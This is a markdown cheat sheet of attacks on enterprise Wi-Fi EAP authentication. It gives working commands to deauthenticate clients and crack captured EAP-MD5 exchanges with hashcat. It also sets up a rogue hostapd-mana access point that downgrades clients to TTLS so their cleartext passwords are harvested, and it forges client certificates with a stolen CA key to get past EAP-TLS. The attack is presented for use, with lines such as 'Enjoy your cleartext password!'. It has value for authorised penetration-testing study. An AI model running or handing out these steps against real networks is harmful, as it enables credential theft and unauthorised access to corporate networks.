# EAP Weaknesses and Misconfigurations

## EAP-MD5 

### 1) Start the capture

    sudo airodump-ng -c CHANNEL_NUM --bssid TARGET_NETWORK_MAC -w md5 wlan0mon

### 2) Transmit deauthentication frames to target station (run this a few times if necessary)

    sudo aireplay-ng -0 4 -a TARGET_MAC -c TARGET_CLIENT_MAC wlan0mon

### 3) Read the exchange

    sudo tshark -r md5-01.cap -Y eap -T fields -e wlan.sa -e eap.code -e eap.type -e eap.identity

### 4) Extract the challenge and the response

    sudo tshark -r md5-01.cap -Y 'eap.type==4' -T fields -e eap.code -e eap.id -e eap.md5.value

### 5) Copy the response and the challenge from the capture without any changes (convert decimal to hexadecimal due to hashcat accepting hex and tshark generates dec)

    cat > md5.hashes <<EOF
    HASH_1:HASH_2:HEX_ID
    EOF

### 6) Crack hashes

    hashcat -m 4800 md5.hashes /home/user/wordlists/wifi-passwords.txt

## Enumerate accepted EAP Methods

Tool: https://github.com/blackarrowsec/EAP_buster

    sudo EAP_buster.sh TARGET_NETWORK_NAME 'DOMAIN\Administrator' wlan1

## Downgrade to a cleartext method

### 1) Monitor packets from a specific channel

Check for a name in the Probes column with no access point broadcasting.

    sudo airodump-ng -c TARGET_CHANNEL_NUM wlan0mon

### 2) Offer the weaker method (Create an EAP user file that offers TTLS and nothing else)

Create directory

    mkdir -p /tmp/downgrade && cd /tmp/downgrade

Gather certificate files

    sudo cp /home/user/ca.crt /home/user/server.crt /home/user/server.key .
    sudo cp /etc/hostapd-wpe/certs/dh dh.pem

Create mana.conf file

    interface=wlan1
    ssid=CorpNet-Mobile
    channel=44
    hw_mode=a
    wpa=2
    wpa_key_mgmt=WPA-EAP
    rsn_pairwise=CCMP
    ieee8021x=1
    eap_server=1
    eap_user_file=/tmp/downgrade/eap_user
    ca_cert=/tmp/downgrade/ca.crt
    server_cert=/tmp/downgrade/server.crt
    private_key=/tmp/downgrade/server.key
    dh_file=/tmp/downgrade/dh.pem
    mana_wpe=1
    mana_credout=/tmp/downgrade/creds.txt

Then,

    printf '*\tTTLS\n' > eap_user
    cat eap_user

### 3) Reset interface

    sudo ip link set wlan1 down
    sudo iw dev wlan1 set type managed
    sudo ip link set wlan1 up

### 4) Start rogue and wait for client to arrive

    sudo /usr/bin/hostapd /tmp/downgrade/mana.conf

Enjoy your cleartext password!

## Defeat EAP-TLS by stealing its CA private key

### 1) Connect to the network (needs credentials)

corpnet.conf

    network={
        ssid="CorpNet"
        scan_ssid=1
        key_mgmt=WPA-EAP
        identity="DOMAIN\user.name"
        password="Password1234"
        eap=PEAP
        phase1="peapver=1"
        phase2="auth=MSCHAPV2"
    }

Then,

    sudo wpa_supplicant -Dn180211 -i wlan1 -c corpnet.conf -B
    sudo dhclient wlan1

### 2) Steal the CA cert and key (depends on use case scenario)

Scenarios can be:

- Directory indexing on a web server

- Leaked on a GitHub/GitLab repository

- Breached CA key on the dark web

- etc.

### 3) Mint a certificate

Create a new key

    openssl req -newkey rsa:2048 -nodes -keyout attacker.key -out attacker.csr -subj '/C=ES/O=CONTOSO/CN=GLOBAL\\GlobalAdmin'

Sign a request

    openssl x509 -req -in attacker.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out attacker.crt -days 365

Verify against authority

    openssl verify -CAfile ca.crt attacker.crt

### 4) Authenticate with the forged certificate

Write a secure.conf file containing the forged certificates and key

    network={
        ssid="CorpNet-Secure"
        scan_ssid=1
        key_mgmt=WPA-EAP
        eap=TLS
        identity="GLOBAL\GlobalAdmin"
        ca_cert="/home/user/ca/ca.crt"
        client_cert="/home/user/ca/attacker.crt"
        private_key="/home/user/ca/attacker.key"
    }

Release the radio before bringing the new profile

    sudo pkill -f 'wpa_supplicant.*wlan1'

Reinitialize with the new profile

    sudo wpa_supplicant -Dn180211 -i wlan1 -c secure.conf -B
    sudo iw dev wlan1 link
    sudo dhclient -v wlan1

### 5) Authenticate and GG

    curl -s -L /tmp/cookie.txt -b /tmp/cookie.txt http://192.168.8.1/login.php
